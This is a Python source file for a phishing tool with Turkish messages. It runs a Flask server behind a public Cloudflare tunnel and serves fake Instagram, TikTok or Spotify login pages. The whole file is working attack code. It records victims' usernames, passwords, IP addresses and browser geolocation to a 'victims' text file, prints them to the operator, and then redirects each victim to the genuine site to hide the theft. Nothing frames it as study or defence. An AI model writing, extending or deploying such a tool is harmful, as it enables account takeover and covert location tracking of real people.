import os
import sys
import subprocess
import logging
import requests
from flask import Flask, render_template, request, redirect, jsonify
from pycloudflared import try_cloudflare

def setup():
    try:
        from flask import Flask, render_template, request, redirect, jsonify
        from pycloudflared import try_cloudflare
    except ImportError:
        subprocess.check_call([sys.executable, "-m", "pip", "install", "flask", "pycloudflared", "requests"])
        sys.exit()

setup()

app = Flask(__name__)
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

target_site = "instagram"

def banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"""
    {"="*45}
 ███████╗███████╗██████╗  ██████╗ ██████╗ ██╗  ██╗██╗███████╗██╗  ██╗███████╗██████╗ 
╚══███╔╝██╔════╝██╔══██╗██╔═══██╗██╔══██╗██║  ██║██║██╔════╝██║  ██║██╔════╝██╔══██╗
  ███╔╝ █████╗  ██████╔╝██║   ██║██████╔╝███████║██║███████╗███████║█████╗  ██████╔╝
 ███╔╝  ██╔══╝  ██╔══██╗██║   ██║██╔═══╝ ██╔══██║██║╚════██║██╔══██║██╔══╝  ██╔══██╗
███████╗███████╗██║  ██║╚██████╔╝██║     ██║  ██║██║███████║██║  ██║███████╗██║  ██║
╚══════╝╚══════╝╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚═╝  ╚═╝╚═╝╚══════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝

    {"="*45}
    [1] Instagram
    [2] TikTok
    [3] Spotify
    {"-"*45}  """)

@app.route('/location', methods=['POST'])
def location():
    data = request.json
    lat = data.get('lat')
    lon = data.get('lon')
    ip = request.remote_addr
    
    print(f"\n[!] KONUM BILGISI GELDI!")
    print(f"[*] IP: {ip}")
    print(f"[*] Koordinatlar: {lat}, {lon}")
    print(f"[*] Google Maps: https://www.google.com/maps?q={lat},{lon}")
    
    with open("kurbanlar.txt", "a", encoding="utf-8") as f:
        f.write(f"IP: {ip} | Konum: {lat},{lon} | Harita: https://www.google.com/maps?q={lat},{lon}\n")
    
    return jsonify({"status": "success"})

@app.route('/', methods=['GET', 'POST'])
def login():
    global target_site
    if request.method == 'POST':
        user = request.form.get('username')
        password = request.form.get('password')
        ip = request.remote_addr
        
        print("\n" + "!"*30)
        print(f"[!] HESAP VERISI GELDI! ({target_site.upper()})")
        print(f"[*] IP: {ip}")
        print(f"[*] KULLANICI: {user}")
        print(f"[*] SIFRE     : {password}")
        print("!"*30 + "\n")
        
        with open("kurbanlar.txt", "a", encoding="utf-8") as f:
            f.write(f"Site: {target_site} | IP: {ip} | User: {user} | Pass: {password}\n")
            
        urls = {
            "instagram": "https://www.instagram.com",
            "tiktok": "https://www.tiktok.com",
            "spotify": "https://www.spotify.com"
        }
        return redirect(urls.get(target_site))
        
    return render_template(f'{target_site}.html')

def start_phishing():
    global target_site
    banner()
    secim = input("Hedef siteyi secin [1-3] > ")
    
    mapping = {"1": "instagram", "2": "tiktok", "3": "spotify"}
    target_site = mapping.get(secim, "instagram")
    
    port = 5000
    try:
        tunnel = try_cloudflare(port)
        link = tunnel.url if hasattr(tunnel, 'url') else tunnel
        
        print(f"\n[+] CANLI LINK: {link}")
        print("[+] Bekleniyor...\n")
        
        app.run(port=port, debug=False, use_reloader=False)
    except Exception as e:
        print(f"[-] Hata: {e}")

if __name__ == '__main__':
    start_phishing()